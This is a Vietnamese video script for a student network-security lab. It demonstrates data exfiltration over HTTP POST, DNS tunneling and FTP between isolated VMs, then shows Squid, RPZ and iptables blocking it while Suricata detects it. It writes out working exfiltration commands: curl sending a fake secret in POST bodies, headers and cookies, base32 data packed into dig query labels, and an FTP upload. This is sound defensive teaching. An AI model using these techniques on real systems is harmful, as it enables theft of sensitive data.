# Kịch bản quay demo — NT140 Đề tài 06

Kịch bản quay video trình diễn lab. Giả định **lab đã dựng + test OK**. Mỗi cảnh ghi
rõ: máy/terminal nào, lệnh gõ (copy-paste), câu thuyết minh, chỉ vào đâu, kỳ vọng thấy
gì. Mạch kể của mỗi kênh: **ctrl (dữ liệu lọt + phát hiện) → block (bị chặn)**.

> Lệnh tham chiếu: `docs/huong-dan-lam-bai.md`. Phân công: `docs/phan-cong.md`.

---

## 0. Chuẩn bị TRƯỚC KHI bấm ghi (làm một lần)

**Bố trí màn hình** — mở sẵn 4 cửa sổ terminal, phóng to font (≥ 16pt) cho dễ đọc:
| Nhãn | Máy | Dùng để |
|---|---|---|
| **GW-mode** | Gateway (Kali) | đổi chế độ, bắt gói |
| **GW-watch** | Gateway (Kali) | theo dõi cảnh báo Suricata trực tiếp |
| **VICTIM** | Victim | chạy kịch bản exfil |
| **EXT** | External | xem dữ liệu nhận / hash |

**Chạy trước (để video gọn):**
```bash
# VICTIM: sinh dữ liệu giả một lần (payload lớn cho bản tự động)
python3 exfil/common/datagen.py

# VICTIM: một "bí mật" giả nhỏ, DỄ ĐỌC, cho phần gõ tay (dữ liệu giả, lab cô lập)
printf 'name=Nguyen Van A;card=4111111111111111;pw=hunter2\n' > /tmp/secret.txt

# GW-watch: theo dõi cảnh báo lab theo thời gian thực (để nguyên suốt buổi quay)
sudo tail -f /var/log/suricata/fast.log | grep --line-buffered -E 'SID|100000|10000'
```

**Mở Wireshark trên Gateway** (hoặc `tcpdump -i any -n`), lọc theo kênh đang quay
(`http`, `dns`, hay `ftp.command`) — để lúc gõ tay thấy ngay gói tin thật.

**Lưu ý DNS:** `lab.env` đã đặt `DNS_MAX_BYTES=2048` nên kênh DNS chỉ gửi ~2 KB
(~54 truy vấn) — demo chạy trong ~1 phút thay vì nhiều giờ nếu gửi full 1 MB. Giữ nguyên.

**Tuỳ chọn — chuẩn bị số liệu cho Cảnh 7:** nếu muốn khoe bảng 12 cấu hình đầy đủ,
chạy ma trận **trước** buổi quay (mất thời gian), rồi trong video chỉ show kết quả:
```bash
sudo bash scripts/run-matrix.sh --runs 5 --benign
python3 analysis/scripts/compute_metrics.py /var/log/exfil-lab/pcap/*.pcap --csv results/tables/all.csv
```

---

## Bố cục video (gợi ý ~11–13 phút)

Mỗi kênh đi theo mạch **thủ công (cơ chế khai thác, gõ tay + Wireshark) → tự động/evasion
(quy mô lớn) → block (bị chặn)** để vừa lộ rõ cơ chế vừa khoe phần nhóm tự viết.

| Cảnh | Nội dung | Thời lượng |
|---|---|---|
| 1 | Giới thiệu mô hình 3 máy | 45s |
| 2 | Nghiệm thu lab (verify) | 30s |
| 3 | HTTP POST: thủ công → tự động → block (Squid) | 2.5 phút |
| 4 | DNS Tunneling: thủ công → tự động → block (RPZ) | 3 phút |
| 5 | FTP Upload: thủ công → tự động → block (iptables) | 2.5 phút |
| 6 | False positive (traffic nền) | 1 phút |
| 7 | Tổng hợp số liệu & kết luận | 1.5 phút |

---

## Cảnh 1 — Giới thiệu mô hình (45s)
- **Chỉ vào:** sơ đồ trong `README.md` / `docs/network-plan.md`.
- **Thuyết minh:** "Lab ba máy trong VirtualBox cô lập: Victim nội bộ, Kali Gateway là
  điểm giám sát tập trung, External mô phỏng bên nhận. Mọi gói giữa Victim và External
  buộc qua Gateway — nơi ta bắt gói và áp biện pháp ngăn chặn. Mục tiêu: giả lập ba kênh
  exfil qua giao thức hợp lệ, rồi đánh giá biện pháp chặn và phát hiện."

## Cảnh 2 — Nghiệm thu lab (30s)
- **Terminal GW-mode:**
```bash
sudo bash lab/gateway/set-mode.sh block
bash scripts/verify.sh gateway
```
- **Chỉ vào:** các dòng `PASS`.
- **Thuyết minh:** "Trước khi demo, kiểm tra lab khoẻ: forwarding bật, resolver/proxy
  chạy, iptables đang ở chế độ chặn. Tất cả PASS."

---

## Cảnh 3 — HTTP POST (2.5 phút)

### 3a. THỦ CÔNG — cơ chế khai thác (gõ tay, thấy rõ dữ liệu giấu ở đâu)
- **GW-mode:** `sudo bash lab/gateway/set-mode.sh ctrl`
- **VICTIM — giấu bí mật thẳng trong body một POST (trông như web bình thường):**
```bash
curl -s -X POST -H "X-Exfil-Session: demo-http" -H "X-Exfil-Final: 1" \
     --data-binary @/tmp/secret.txt http://10.10.20.10:8080/upload
```
- **(tuỳ chọn) giấu trong header hoặc cookie:**
```bash
curl -s -X POST -H "X-Exfil-Session: demo-h2" -H "X-Exfil-Final: 1" \
     -H "X-Exfil-Data: $(base64 -w0 /tmp/secret.txt)" http://10.10.20.10:8080/upload
curl -s -X POST -H "X-Exfil-Session: demo-h3" -H "X-Exfil-Final: 1" \
     -H "Cookie: exfil=$(base64 -w0 /tmp/secret.txt)" http://10.10.20.10:8080/upload
```
- **Chỉ vào:** trong **Wireshark**, mở gói POST → thấy chuỗi `card=4111...` ngay trong
  body/header/cookie. Receiver trả JSON kèm số byte và `sha256` của đúng dữ liệu vừa nhận
  (muốn hiện `match:true` thì thêm `-H "X-Exfil-Sha256: $(sha256sum /tmp/secret.txt | cut -d' ' -f1)"`).
- **Thuyết minh:** "Dữ liệu nhạy cảm nằm gọn trong một request POST trông vô hại —
  trường bị khai thác là body, header hoặc cookie."

### 3b. TỰ ĐỘNG + EVASION — kẻ tấn công làm thật ở quy mô lớn
- **GW-mode:**
```bash
sudo bash lab/gateway/capture.sh timed http evasion ctrl 01 60
```
- **VICTIM (chạy ngay khi capture bắt đầu):**
```bash
bash exfil/run_scenario.sh http evasion
```
- **EXT — chứng minh lọt qua:**
```bash
tail -n 3 /var/log/exfil-lab/http-receiver.log
```
- **Chỉ vào:** dòng `ASSEMBLED ... match=True` (hash khớp = dữ liệu tái dựng đúng) và
  cảnh báo `HTTP POST burst` nảy ở GW-watch.
- **Thuyết minh:** "Chế độ chưa chặn: nhiều POST nhỏ giả analytics beacon. External
  ráp lại đúng, hash khớp — dữ liệu đã lọt. Nhưng Suricata vẫn bắt được đặc trưng tần
  suất: một nguồn bắn hàng loạt POST trong thời gian ngắn."

### 3c. BLOCK — Squid chặn
- **GW-mode:**
```bash
sudo bash lab/gateway/set-mode.sh block
```
- **VICTIM — gõ lại lệnh thủ công + thử baseline (nguyên file > 64 KB):**
```bash
# cùng lệnh curl thủ công ở 3a -> giờ bị chặn
curl -s -X POST -H "X-Exfil-Session: demo-blk" -H "X-Exfil-Final: 1" \
     --data-binary @/tmp/secret.txt http://10.10.20.10:8080/upload
```
```bash
bash exfil/run_scenario.sh http baseline
```
- **EXT:**
```bash
sudo tail -n 5 /var/log/squid/access.log
```
- **Chỉ vào:** dòng `TCP_DENIED` / `ERR_TOO_BIG` trong Squid.
- **Thuyết minh:** "Bật chặn: HTTP buộc qua Squid, body vượt 64 KB bị từ chối ngay tại
  proxy — baseline không gửi nổi byte nào. Biến thể evasion chia nhỏ thì né được giới
  hạn kích thước nhưng để lại dấu vết tần suất như vừa thấy. Không có luật vạn năng,
  cần phối hợp hai lớp."

---

## Cảnh 4 — DNS Tunneling (3 phút)

### 4a. THỦ CÔNG — cơ chế khai thác (mã hoá bí mật thành nhãn tên miền)
- **GW-mode:** `sudo bash lab/gateway/set-mode.sh ctrl`
- **VICTIM — mã hoá base32 rồi gửi một truy vấn tunneling bằng `dig`:**
```bash
SECRET=$(echo -n 'card=4111111111111111' | base32 | tr -d '=' | tr 'A-Z' 'a-z')
echo "$SECRET"
dig +short 0000.$SECRET.demo.tunnel.lab @10.10.10.1
```
- **EXT — tái dựng chính "bí mật" vừa gửi:**
```bash
python3 lab/external/dns/reconstruct_dns.py /var/log/named/query.log --zone tunnel.lab
```
- **Chỉ vào:** trong **Wireshark** thấy truy vấn có nhãn dài loằng ngoằng; reconstruct in
  lại đúng `card=4111...`.
- **Thuyết minh:** "DNS sinh ra để phân giải tên, nhưng mình nhét dữ liệu đã mã hoá
  base32 vào nhãn con — biến nó thành kênh lén. Trường bị khai thác là subdomain."

### 4b. TỰ ĐỘNG — gửi cả tệp qua DNS
- **GW-mode:**
```bash
sudo bash lab/gateway/capture.sh timed dns baseline ctrl 01 60
```
- **VICTIM:**
```bash
bash exfil/run_scenario.sh dns baseline
```
- **Chỉ vào:** dòng `sha256(du lieu da gui ...)` client in ra.
- **EXT — tái dựng & so hash:**
```bash
python3 lab/external/dns/reconstruct_dns.py /var/log/named/query.log --zone tunnel.lab
```
- **Chỉ vào:** `sha256` tái dựng **trùng** với hash client in ở Victim → dữ liệu qua DNS
  đã về đích. Cảnh báo `DNS tunneling` / `query name dai` nảy ở GW-watch.
- **Thuyết minh:** "Dữ liệu được mã hoá base32 nhét vào nhãn tên truy vấn, đi hai chặng
  qua resolver nội bộ. External ghép các đoạn, hash khớp. Tên truy vấn dài và entropy
  cao bất thường — đó là tín hiệu phát hiện."

### 4c. BLOCK — RPZ trả NXDOMAIN
- **GW-mode:**
```bash
sudo bash lab/gateway/set-mode.sh block
```
- **VICTIM — gõ lại đúng truy vấn thủ công ở 4a + domain hợp lệ:**
```bash
dig +short 0000.$SECRET.demo.tunnel.lab @10.10.10.1   # ky vong: rong (NXDOMAIN)
dig +short lab.internal @10.10.10.1                     # ky vong: van tra loi
```
- **Chỉ vào:** `tunnel.lab` ra NXDOMAIN, `lab.internal` vẫn có đáp án.
- **Thuyết minh:** "Bật chặn: resolver nội bộ áp RPZ, trả NXDOMAIN cho mọi tên thuộc
  zone tunneling — cắt kênh ngay tại resolver, cả baseline lẫn evasion. Mà domain nghiệp
  vụ trong whitelist vẫn phân giải bình thường. iptables đồng thời chặn DNS gửi thẳng ra
  ngoài để Victim không vòng qua resolver khác."

### 4d. (tuỳ chọn) Bằng chứng entropy offline
- **GW:**
```bash
python3 analysis/entropy_dns.py $ZEEK_HOME/logs/current/dns.log
```
- **Thuyết minh:** "Nguồn bằng chứng thứ hai, độc lập với pcap: tính entropy/độ dài từ
  Zeek log, gom theo nguồn — kết luận trùng khớp."

---

## Cảnh 5 — FTP Upload (2.5 phút)

### 5a. THỦ CÔNG — cơ chế khai thác (gõ từng lệnh FTP)
- **GW-mode:** `sudo bash lab/gateway/set-mode.sh ctrl`
- **VICTIM — một phiên FTP thủ công, thấy rõ USER/PASS/PASV/STOR:**
```bash
ftp -nv 10.10.20.10 <<'EOF'
user labftp ftp_lab_only
passive
put /tmp/secret.txt
bye
EOF
```
- **Chỉ vào:** trong **Wireshark** (lọc `ftp`) thấy lệnh cleartext `STOR secret.txt` và
  phản hồi `226 Transfer complete`.
- **Thuyết minh:** "FTP dễ quan sát nhất: lệnh cleartext, mẫu STOR rất đặc trưng. Lạm
  dụng đúng chức năng — overt misuse. Trường bị khai thác là nội dung file qua STOR."

### 5b. TỰ ĐỘNG — gửi payload lớn + so hash
- **GW-mode:**
```bash
sudo bash lab/gateway/capture.sh timed ftp baseline ctrl 01 60
```
- **VICTIM:**
```bash
bash exfil/run_scenario.sh ftp baseline
```
- **EXT — so hash file nhận:**
```bash
sha256sum /home/labftp/upload/ftp*
cat $ZEEK_HOME/logs/current/ftp.log | grep STOR
```
- **Chỉ vào:** hash file khớp + dòng STOR trong Zeek `ftp.log`.
- **Thuyết minh:** "FTP là kênh dễ quan sát nhất: lệnh cleartext, mẫu STOR rõ ràng.
  Chưa chặn thì file lên trọn vẹn, hash khớp."

### 5c. BLOCK — iptables chặn ở bắt tay TCP
- **GW-mode:**
```bash
sudo bash lab/gateway/set-mode.sh block
```
- **VICTIM — gõ lại phiên FTP thủ công ở 5a → treo/timeout ngay:**
```bash
ftp -nv 10.10.20.10 <<'EOF'
user labftp ftp_lab_only
passive
put /tmp/secret.txt
bye
EOF
```
- **GW-mode — đếm gói bị drop:**
```bash
sudo iptables -L FORWARD -v -n | grep -E 'DROP|21'
```
- **Chỉ vào:** client báo lỗi kết nối; cột counter DROP tăng.
- **Thuyết minh:** "Bật chặn: egress filtering mặc định cấm cổng 21 và dải Passive,
  chỉ whitelist IP FTP hợp lệ. External ngoài whitelist bị chặn ngay ở bắt tay TCP —
  chưa tới được lệnh STOR, 0 byte lọt ở cả hai biến thể."

---

## Cảnh 6 — False positive (1 phút)
- **VICTIM — sinh traffic hợp lệ nền (ở chế độ block):**
```bash
python3 exfil/common/benign_traffic.py --channel dns --duration 20
```
- **Chỉ vào:** GW-watch **không** nảy cảnh báo cho traffic này.
- **Thuyết minh:** "Đánh giá luôn đi kèm hai chỉ số: dữ liệu lọt qua VÀ false positive.
  Chạy traffic hợp lệ nền — truy vấn DNS thường, duyệt web — biện pháp không chặn nhầm,
  luật không báo động giả. Ngưỡng được chỉnh đủ cao để tránh phiền nhiễu."

---

## Cảnh 7 — Tổng hợp số liệu & kết luận (1.5 phút)
- **GW — mở bảng/biểu đồ đã chuẩn bị:**
```bash
column -s, -t < results/tables/all.csv | less -S
```
- **Chỉ vào:** so cột **dữ liệu lọt qua** ctrl ↔ block cho từng kênh; throughput;
  entropy DNS.
- **Thuyết minh:** "Tổng hợp 12 cấu hình: ở chế độ block, dữ liệu lọt qua giảm mạnh —
  DNS và FTP về gần 0 nhờ RPZ và whitelist IP, HTTP chặn gọn baseline còn evasion chỉ
  rò rỉ chậm và để lại dấu vết. Mỗi kênh có nguyên nhân chủ đạo riêng nên biện pháp
  cũng khác nhau. Kết luận: quan sát ở kênh truyền — không chỉ ở endpoint — cho phép
  vừa phát hiện vừa hạn chế exfiltration, và hiệu quả phải đo bằng cả hai chỉ số."

---

## Mẹo quay
- Mỗi cảnh **đổi chế độ xong chờ 1–2 giây** rồi mới chạy kịch bản (iptables/RPZ cần
  thời gian áp).
- Để **GW-watch** (`tail -f` Suricata) luôn hiện một góc màn hình — cảnh báo nảy
  real-time rất "ăn hình".
- Nếu lỡ tay, chạy lại được: kịch bản idempotent, mỗi phiên có session id riêng.
- Quay ở độ phân giải đủ lớn, font terminal to để chữ đọc được khi nén video.

## Phương án rút gọn (nếu cần video ≤ 6 phút)
- Mỗi kênh chỉ quay **một biến thể**, nhảy thẳng cặp ctrl → block.
- Gộp Cảnh 6 vào phần DNS (chạy benign ngay sau 4b).
- Số liệu Cảnh 7 chuẩn bị sẵn ảnh/biểu đồ, không chạy `compute_metrics` trực tiếp.
